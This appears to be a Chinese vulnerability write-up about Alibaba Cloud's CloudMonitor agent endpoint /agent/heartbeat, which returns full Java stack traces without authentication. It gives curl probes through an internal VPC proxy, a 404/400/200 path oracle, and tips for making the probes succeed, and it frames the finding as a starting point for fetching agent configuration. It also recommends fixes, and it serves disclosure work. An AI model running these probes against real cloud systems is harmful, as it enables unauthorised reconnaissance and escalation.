# 阿里云云监控 cms-cloudmonitor `/agent/heartbeat` 未鉴权可达 + 完整 Java 栈外抛

## 一句话

云监控 agent 的配置交换控制面 `cms-cloudmonitor.aliyun.com`（内部包 `com.aliyun.tianji.cloudmonitor`）
`POST /agent/heartbeat` 不做调用方鉴权：任意能到达它的进程提交 `{}`，
服务端 Gson 严格解析失败后把 **约 8.8KB 完整 Java 栈** 作为 **HTTP 200** 响应体原样返回。

## 前置条件

- 位于该服务所在云 VPC 内、可路由到 agent 出网代理 `http://100.100.27.15:3128` 的任意主机
  （已控 ECS / 容器 / 任意云内进程均可）。
- **必须用域名** `cms-cloudmonitor.aliyun.com`，不能换成 IP —— 代理 ACL 是精确域名白名单，
  IP 字面量与跨段目的统一回 `403 X-Squid-Error: ERR_ACCESS_DENIED`。
- **不要**加 `Content-Type: application/json`：前置 Tengine 会直接回 400 / 0B，请求到不了应用。
- 走 `http`（80）。同路径 `https` 恒 400 / 0B。
- 无需账号、Cookie、Token、AK。

## 复现步骤

### 1) 进入业务 handler 并触发栈泄露

```bash
curl -sS -m8 -x http://100.100.27.15:3128 \
  -X POST -d '{}' \
  http://cms-cloudmonitor.aliyun.com/agent/heartbeat
```

响应（HTTP 200，约 8862B）：

```json
{"error":"com.google.gson.JsonSyntaxException: com.google.gson.stream.MalformedJsonException: ...
 at com.aliyun.tianji.cloudmonitor.agent.ConfigExchangeService.exchange(ConfigExchangeService.java:46)
 at com.aliyun.tianji.cloudmonitor.api.agent.MainController.heartbeat(MainController.java:43)
 ...
 at com.aliyun.tianji.cloudmonitor.gzip.GzipFilter.doFilter(GzipFilter.java:26)
 ...
 at com.aliyun.tianji.cloudmonitor.permission.aspect.CallerContextInitFilter.doFilterInternal(CallerContextInitFilter.java:39)
 ..."}
```

泄露物：完整内部包名 `com.aliyun.tianji.cloudmonitor`、精确类名 + 行号、方法调用链
（`MainController.heartbeat` → `ConfigExchangeService.exchange`）、
`GzipFilter` / `CallerContextInitFilter` 过滤器链、Tomcat 7 运行栈世代。

重复 3 次回包 8862/8863/8865B 同形 ⇒ 非偶发，响应大小只随栈中地址/长度轻微浮动。

### 2) 确认结构化体也已进入 `exchange()`（为取配置铺路）

```bash
curl -sS -m8 -x http://100.100.27.15:3128 \
  -X POST -d '{"instanceId":"<i-xxxxxxxxxxxxxxxxx>"}' \
  http://cms-cloudmonitor.aliyun.com/agent/heartbeat
```

返回仍为 `MalformedJsonException (line 1 column N)`（8865B），说明该体已被 `exchange()` 接收并做
**严格** Gson 解析 —— 字段名、类型、嵌套层级必须与真实 agent 心跳报文完全一致，
否则只会在解析阶段被打回。**尚未**观察到换出配置数据，本条只证明可达性与栈泄露。

### 3) 路径 oracle（区分「路径不存在」与「handler 存在」）

```bash
curl -sS -m8 -x http://100.100.27.15:3128 \
  http://cms-cloudmonitor.aliyun.com/agent/config
```

```
HTTP/1.1 404 Not Found
...  Apache Tomcat/7.0.85.2295 Error report
     (响应头带 x-acs-request-id)
```

未知 `/agent/*` 路径被透传到后端 Tomcat 并回 Tomcat 默认错误页，
而 `/agent/heartbeat` 回 200 + 业务异常 ⇒ 可用 404/400/200 三类回包做路径存在性判定。

## 判据汇总

| 现象 | 结论 |
|---|---|
| POST `/agent/heartbeat` + `{}` → 200，body 以 `{"error":"com.google.gson.JsonSyntaxException` 开头 | 未鉴权进 handler + 栈泄露成立 |
| 200 且含 `MainController.heartbeat(MainController.java:43)` / `ConfigExchangeService.exchange(...:46)` | 确认具体 handler 与类/行号 |
| body 为 `MalformedJsonException(line 1 column N)` | 该体已进入 `exchange()`，被 Gson 严格解析 |
| `/agent/<unknown>` → 404 + `Apache Tomcat/7.0.85.x Error report` | 路径透传到后端 Tomcat，可作 oracle |
| 403 + `X-Squid-Error: ERR_ACCESS_DENIED` | 代理 ACL 拒绝（多半是用了 IP 或非白名单域），与目标无关 |
| 400 / 0B | 多半加了 `Content-Type: application/json` 或走了 https，请求没到应用 |

## 失败时的常见原因

1. **用 IP 代替域名**：Squid 是 `dstdomain` 精确匹配，IP 一律 403，看起来像"目标不可达"。
2. **加了 JSON Content-Type**：前置 Tengine 直回 400/0B，会误判为"已修复"。
3. **走 https**：同路径恒 400/0B，当前控制面只在该 http 入口暴露该行为。
4. **空 body**：400，拿不到栈（必须至少给一个可解析失败的非空体，`{}` 最省事）。
5. **从公网直连**：这是云内服务面，公网不可达；必须从 VPC 内或经上述白名单代理。
6. **把 200 当成代理无限制**：`200 + gson 报错` 只说明请求到了后端，不代表代理能访问其他目的
   （代理 ACL 边界见 kb id=557）。

## 价值定位

- 纯信息泄露（severity low）：**未换出任何配置数据**，不构成凭据/数据获取。
- 实际用途两重：
  1. **精确指纹** —— 内部包名、类/行号、过滤器链（`GzipFilter`、`CallerContextInitFilter`、
     定制 Tomcat Valve / 分布式追踪过滤器）、Tomcat 7.0.85.x 世代；
  2. **oracle** —— 用 404/400/200 与错误码判定该服务在线状态、多入口差异，
     并可作为后续按真实 agent 心跳报文模板取 instance 维度配置的起点。
- 报告定性：agent 控制面**对内网全部来源开放且无调用方鉴权**，任意 VPC 进程可触发；
  修复方向是限制来源（仅可信 agent 网段/双向 TLS）并禁止把内部异常栈回吐给客户端。

## 相关条目

- kb id=556：同 task#4 的另一条云监控面 —— `cms-metrichub /metric/custom/upload` 未鉴权 + 栈泄露
  （不同主机、不同应用：Spring Boot 1.5 + Jetty 9.4）。判据形态可互相印证。
- kb id=557：`100.100.27.15:3128` 代理本身的 ACL 边界（负面情报）——
  只放行少数精确域名 + CONNECT 仅 443，不能跨段；本条是在其白名单内做的应用层验证。